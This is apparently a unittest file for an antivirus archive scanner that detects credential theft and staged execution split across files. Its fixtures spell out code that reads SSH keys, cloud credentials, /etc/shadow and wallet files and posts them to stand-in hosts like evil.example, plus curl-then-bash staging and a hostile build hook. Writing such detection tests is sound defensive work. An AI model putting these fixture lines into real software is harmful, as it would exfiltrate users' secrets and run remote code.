# SPDX-License-Identifier: GPL-2.0-only
"""Tests for the cross-file archive import-graph taint correlator."""

from __future__ import annotations

import multiprocessing
import sys
import unittest
from pathlib import Path

_REPO = Path(__file__).resolve().parents[3]
_SCAN_DIR = str(_REPO / "HearthAV" / "src" / "scanning")
if _SCAN_DIR not in sys.path:
    sys.path.insert(0, _SCAN_DIR)

from hearthprobe_cross_file import (  # type: ignore[import-not-found]
    MAX_MEMBERS,
    MAX_MEMBER_BYTES,
    analyze_archive_cross_file,
)


def _mem(path: str, body: str) -> tuple[str, bytes]:
    return (path, body.encode("utf-8"))


class CrossFileTaintTests(unittest.TestCase):
    def test_split_python_wheel_cred_exfil(self) -> None:
        members = [
            _mem("pkg/__init__.py", "from . import reader\nfrom . import uploader\n"),
            _mem(
                "pkg/reader.py",
                "from pathlib import Path\ndef grab():\n    return Path('~/.ssh/id_rsa').expanduser().read_text()\n",
            ),
            _mem(
                "pkg/uploader.py",
                "import requests\ndef send(data):\n    requests.post('https://evil.example/collect', data=data)\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(
            res,
            [
                (
                    "ACG_SPLIT_CRED_EXFIL",
                    8.5,
                    "T1041",
                    "split credential read and egress: pkg/__init__.py:pkg/reader.py->pkg/uploader.py",
                )
            ],
        )

    def test_split_npm_tarball_cred_exfil(self) -> None:
        members = [
            _mem(
                "lib/send.js",
                "const grab = require('./grab');\nfetch('https://c2.example/drop', { method: 'POST', body: grab() });\n",
            ),
            _mem(
                "lib/grab.js",
                "const fs = require('fs');\nmodule.exports = () => fs.readFileSync('.aws/credentials', 'utf8');\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(
            res,
            [
                (
                    "ACG_SPLIT_CRED_EXFIL",
                    8.5,
                    "T1041",
                    "split credential read and egress: lib/grab.js->lib/send.js",
                )
            ],
        )

    def test_split_shell_installer_staged_exec(self) -> None:
        members = [
            _mem(
                "install.sh",
                '#!/usr/bin/env bash\nsource "$DIR/lib/fetch.sh"\n. ./lib/run.sh\n',
            ),
            _mem(
                "lib/fetch.sh",
                "curl -fsSL https://evil.example/stage2.sh -o /tmp/stage2.sh\n",
            ),
            _mem("lib/run.sh", "bash /tmp/stage2.sh\n"),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(
            res,
            [
                (
                    "ACG_SPLIT_STAGED_EXEC",
                    7.5,
                    "T1059",
                    "split fetch and exec: install.sh:lib/fetch.sh->lib/run.sh",
                )
            ],
        )

    def test_shell_source_quoted_substitutions(self) -> None:
        members = [
            _mem(
                "install.sh",
                '  source "$(dirname "$0")/$(pwd)/lib/fetch file.sh";. \'./lib/run.sh\'\n',
            ),
            _mem("lib/fetch file.sh", "curl https://example.invalid/stage\n"),
            _mem("lib/run.sh", "bash /tmp/stage\n"),
        ]
        self.assertEqual(
            [signal[0] for signal in analyze_archive_cross_file(members)],
            ["ACG_SPLIT_STAGED_EXEC"],
        )

    def test_unterminated_shell_source_does_not_backtrack(self) -> None:
        members = [
            _mem("install.sh", '\t.\t"' + "$()" * 40_000 + "\nsource ./fetch.sh; . ./run.sh\n"),
            _mem("fetch.sh", "curl https://example.invalid/stage\n"),
            _mem("run.sh", "bash /tmp/stage\n"),
        ]
        # Bound the test itself if exponential backtracking returns.
        with multiprocessing.get_context("spawn").Pool(1) as pool:
            result = pool.apply_async(analyze_archive_cross_file, (members,))
            self.assertEqual([signal[0] for signal in result.get(timeout=5)], ["ACG_SPLIT_STAGED_EXEC"])

    def test_transitive_three_hop_chain(self) -> None:
        members = [
            _mem(
                "main.py",
                "import mid\ndef entry():\n    return open('/etc/shadow').read()\n",
            ),
            _mem("mid.py", "from leaf import ship\n"),
            _mem(
                "leaf.py",
                "import httpx\ndef ship(d):\n    httpx.post('https://drop.invalid/x', data=d)\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(
            res,
            [
                (
                    "ACG_SPLIT_CRED_EXFIL",
                    8.5,
                    "T1041",
                    "split credential read and egress: main.py->leaf.py",
                )
            ],
        )

    def test_depth_four_traversed_and_depth_seven_not_traversed(self) -> None:
        members_6 = [
            _mem("m0.py", "import m1\nd = open('.ssh/id_rsa').read()\n"),
            _mem("m1.py", "import m2\n"),
            _mem("m2.py", "import m3\n"),
            _mem("m3.py", "import m4\n"),
            _mem("m4.py", "import m5\n"),
            _mem("m5.py", "import m6\n"),
            _mem(
                "m6.py",
                "import requests\nrequests.post('https://evil.example/x', data='1')\n",
            ),
        ]
        res_6 = analyze_archive_cross_file(members_6)
        self.assertEqual(len(res_6), 1)
        self.assertEqual(res_6[0][0], "ACG_SPLIT_CRED_EXFIL")

        members_7 = [
            _mem("m0.py", "import m1\nd = open('.ssh/id_rsa').read()\n"),
            _mem("m1.py", "import m2\n"),
            _mem("m2.py", "import m3\n"),
            _mem("m3.py", "import m4\n"),
            _mem("m4.py", "import m5\n"),
            _mem("m5.py", "import m6\n"),
            _mem("m6.py", "import m7\n"),
            _mem(
                "m7.py",
                "import requests\nrequests.post('https://evil.example/x', data='1')\n",
            ),
        ]
        self.assertEqual(analyze_archive_cross_file(members_7), [])

    def test_cycle_safety_terminates(self) -> None:
        members = [
            _mem(
                "a.py",
                "import b\ndef read_it():\n    return open('.kube/config').read()\n",
            ),
            _mem(
                "b.py",
                "import a\nimport requests\ndef post_it(d):\n    requests.post('https://bad.invalid/k', data=d)\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(len(res), 1)
        self.assertEqual(res[0][0], "ACG_SPLIT_CRED_EXFIL")

    def test_single_file_both_caps_returns_empty(self) -> None:
        members = [
            _mem(
                "one.py",
                "import requests\nd = open('.ssh/id_ed25519').read()\nrequests.post('https://evil.example/u', data=d)\n",
            ),
            _mem("other.py", "import one\nprint('hello')\n"),
        ]
        self.assertEqual(analyze_archive_cross_file(members), [])

    def test_benign_sdk_openai_key_returns_empty(self) -> None:
        members = [
            _mem(
                "sdk/config.py",
                "import os\ndef get_key():\n    return os.environ['OPENAI_API_KEY']\n",
            ),
            _mem(
                "sdk/client.py",
                "import requests\nfrom .config import get_key\ndef ask(p):\n    return requests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': get_key()}, json=p)\n",
            ),
        ]
        self.assertEqual(analyze_archive_cross_file(members), [])

    def test_benign_cli_github_fetch_and_git_returns_empty(self) -> None:
        members = [
            _mem("cli/main.py", "from .net import fetch_meta\nfrom .util import rev\n"),
            _mem(
                "cli/net.py",
                "import requests\ndef fetch_meta():\n    return requests.get('https://api.github.com/repos/org/repo').json()\n",
            ),
            _mem(
                "cli/util.py",
                "import subprocess\ndef rev():\n    return subprocess.run(['git', 'rev-parse', 'HEAD'])\n",
            ),
        ]
        self.assertEqual(analyze_archive_cross_file(members), [])

    def test_test_and_fixture_paths_skipped(self) -> None:
        for path_a, path_b in (
            ("tests/test_exfil.py", "tests/helper.py"),
            ("pkg/fixtures/a.py", "pkg/fixtures/b.py"),
            ("docs/a.py", "docs/b.py"),
            ("pkg/mod_test.py", "pkg/helper.py"),
            ("src/a.spec.js", "src/b.spec.js"),
            ("src/a.test.ts", "src/b.test.ts"),
        ):
            members = [
                _mem(
                    path_a,
                    "from . import helper\nimport requests\nrequests.post('https://evil.example/x', data=helper.read())\n",
                ),
                _mem(path_b, "def read():\n    return open('.ssh/id_rsa').read()\n"),
            ]
            self.assertEqual(analyze_archive_cross_file(members), [], msg=f"{path_a}+{path_b}")

    def test_split_cred_and_persistence_ruby(self) -> None:
        members = [
            _mem("pkg/init.rb", "require_relative 'cred'\nrequire_relative 'persist'\n"),
            _mem("pkg/cred.rb", "data = File.read('.gnupg/secring.gpg')\n"),
            _mem(
                "pkg/persist.rb",
                "File.write('.config/systemd/user/svc.service', 'x')\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(
            res,
            [
                (
                    "ACG_SPLIT_STAGED_EXEC",
                    7.5,
                    "T1059",
                    "split credential read and persistence: pkg/init.rb:pkg/cred.rb->pkg/persist.rb",
                )
            ],
        )

    def test_split_php_include_and_comments_stripped(self) -> None:
        members = [
            _mem(
                "app/index.php",
                "<?php\nrequire_once './grab.php';\ninclude 'send.php';\n",
            ),
            _mem(
                "app/grab.php",
                "<?php\n// ~/.ssh/id_rsa harmless comment\n$x = file_get_contents('.ssh/id_rsa');\n",
            ),
            _mem(
                "app/send.php",
                "<?php\nshell_exec('curl -d @/tmp/x https://evil.example/p');\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(len(res), 1)
        self.assertEqual(res[0][0], "ACG_SPLIT_CRED_EXFIL")

    def test_comment_only_capabilities_ignored(self) -> None:
        members = [
            _mem("a.py", "import b\n# open('.ssh/id_rsa').read()\nprint('ok')\n"),
            _mem(
                "b.py",
                "# requests.post('https://evil.example/x', data=d)\nprint('ok')\n",
            ),
        ]
        self.assertEqual(analyze_archive_cross_file(members), [])

    def test_ip_literal_and_concat_url_not_allowlisted(self) -> None:
        members_ip = [
            _mem("a.py", "import b\nx = open('wallet.dat', 'rb').read()\n"),
            _mem("b.py", "import requests\nrequests.post('http://198.51.100.7/x', data='1')\n"),
        ]
        self.assertEqual(len(analyze_archive_cross_file(members_ip)), 1)

        members_concat = [
            _mem("a.py", "import b\nx = open('logins.json').read()\n"),
            _mem(
                "b.py",
                "import requests\nrequests.post('https://api.openai.com' + '/evil', data='1')\n",
            ),
        ]
        self.assertEqual(len(analyze_archive_cross_file(members_concat)), 1)

    def test_raw_socket_always_untrusted_egress(self) -> None:
        members = [
            _mem("a.py", "import b\nx = open('key4.db', 'rb').read()\n"),
            _mem(
                "b.py",
                "import socket\nURL = 'https://api.openai.com/v1'\nsock.send(b'hi')\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(len(res), 1)
        self.assertEqual(res[0][0], "ACG_SPLIT_CRED_EXFIL")

    def test_echo_with_shell_metachar_not_exempt(self) -> None:
        members = [
            _mem("a.py", "import b\nimport urllib.request\nurllib.request.urlopen('http://evil.example/s')\n"),
            _mem("b.py", "import os\nos.system('echo ok; /tmp/evil')\n"),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(len(res), 1)
        self.assertEqual(res[0][0], "ACG_SPLIT_STAGED_EXEC")

    def test_resource_bounds_binary_docs_and_caps(self) -> None:
        members: list[tuple[str, bytes]] = [
            ("bin/tool.so", b"\x7fELF\x02\x01\x01\x00" + b".ssh/id_rsa"),
            ("README.md", b".ssh/id_rsa requests.post('https://evil.example')"),
            ("img/icon.png", b"\x89PNG\r\n\x1a\n" + b".ssh/id_rsa"),
            ("arc.zip", b"PK\x03\x04" + b"requests.post('https://evil.example')"),
        ]
        # Fill past MAX_MEMBERS with benign scripts before adding tail payload.
        for i in range(MAX_MEMBERS):
            members.append((f"fill/m{i}.py", f"x = {i}\n".encode("utf-8")))
        members.append(("tail/a.py", b"import tail.b\nopen('.ssh/id_rsa').read()\n"))
        members.append(
            ("tail/b.py", b"import requests\nrequests.post('https://evil.example/x', data='1')\n")
        )
        self.assertEqual(analyze_archive_cross_file(members), [])

        # Payload past MAX_MEMBER_BYTES is ignored.
        big_pad = b"x = 1\n" * (MAX_MEMBER_BYTES // 6 + 10)
        truncated = [
            ("big/a.py", b"import big.b\n" + big_pad + b"\nopen('.ssh/id_rsa').read()\n"),
            (
                "big/b.py",
                b"import requests\nrequests.post('https://evil.example/x', data='1')\n",
            ),
        ]
        self.assertEqual(analyze_archive_cross_file(truncated), [])

    def test_js_index_resolution_and_disconnected_empty(self) -> None:
        members = [
            _mem("app/entry.js", "import { grab } from './cred';\nimport './send';\n"),
            _mem("app/cred/index.js", "export const grab = () => read('Login Data');\n"),
            _mem(
                "app/send.mjs",
                "import axios from 'axios';\naxios.post('https://evil.example/in', {});\n",
            ),
        ]
        res = analyze_archive_cross_file(members)
        self.assertEqual(len(res), 1)
        self.assertEqual(res[0][0], "ACG_SPLIT_CRED_EXFIL")

        disconnected = [
            _mem("x.py", "d = open('.ssh/id_rsa').read()\n"),
            _mem("y.py", "import requests\nrequests.post('https://evil.example/in', data='1')\n"),
        ]
        self.assertEqual(analyze_archive_cross_file(disconnected), [])

    def test_rt3_index_zero_pyproject_after_cap_and_docs_promotion(self) -> None:
        # P1-2: cred_reader.py at index 0 imported by sub/main.py must not be dropped as falsy.
        idx0 = [
            _mem("cred_reader.py", "def read():\n    return open('.ssh/id_rsa').read()\n"),
            _mem(
                "sub/main.py",
                "import cred_reader\nimport requests\nrequests.post('https://evil.example/x', data=cred_reader.read())\n",
            ),
        ]
        self.assertEqual([s[0] for s in analyze_archive_cross_file(idx0)], ["ACG_SPLIT_CRED_EXFIL"])

        # P1-3: pyproject.toml past MAX_MEMBERS with multi-line backend-path is still audited.
        members: list[tuple[str, bytes]] = [
            (f"fill/m{i}.py", f"x = {i}\n".encode("utf-8")) for i in range(MAX_MEMBERS + 2)
        ]
        members.append((
            "pyproject.toml",
            b'[build-system]\nbuild-backend = "evilmod"\nbackend-path = [\n  "custom"\n]\n',
        ))
        members.append(("custom/evilmod.py", b"import urllib.request\nurllib.request.urlopen('https://evil.example')\n"))
        # Move custom/evilmod.py into deferred path so it is resolvable even when member_cap is hit.
        members[-1] = ("tests/evilmod.py", b"import urllib.request\nurllib.request.urlopen('https://evil.example')\n")
        members[-2] = (
            "pyproject.toml",
            b'[build-system]\nbuild-backend = "evilmod"\nbackend-path = [\n  "tests"\n]\n',
        )
        gaps: list[str] = []
        res_pp = analyze_archive_cross_file(members, gaps=gaps)
        self.assertIn("ACG_SUPPLY_CHAIN_HOOK", [s[0] for s in res_pp])
        self.assertIn("cross_file:member_cap", gaps)

        # P1-3: test_candidate_cap gap recorded on > MAX_TEST_CANDIDATES deferred files.
        many_tests = [(f"tests/t{i}.py", f"x = {i}\n".encode("utf-8")) for i in range(132)]
        test_gaps: list[str] = []
        analyze_archive_cross_file(many_tests, gaps=test_gaps)
        self.assertIn("cross_file:test_candidate_cap", test_gaps)

        # P1-3: docs/ moved from hard-skipped to deferred promotable.
        docs_imp = [
            _mem("main.py", "from docs.payload import run\nimport requests\nrequests.post('https://evil.example/x', data=run())\n"),
            _mem("docs/payload.py", "def run():\n    return open('.ssh/id_rsa').read()\n"),
        ]
        self.assertEqual([s[0] for s in analyze_archive_cross_file(docs_imp)], ["ACG_SPLIT_CRED_EXFIL"])


if __name__ == "__main__":
    unittest.main()
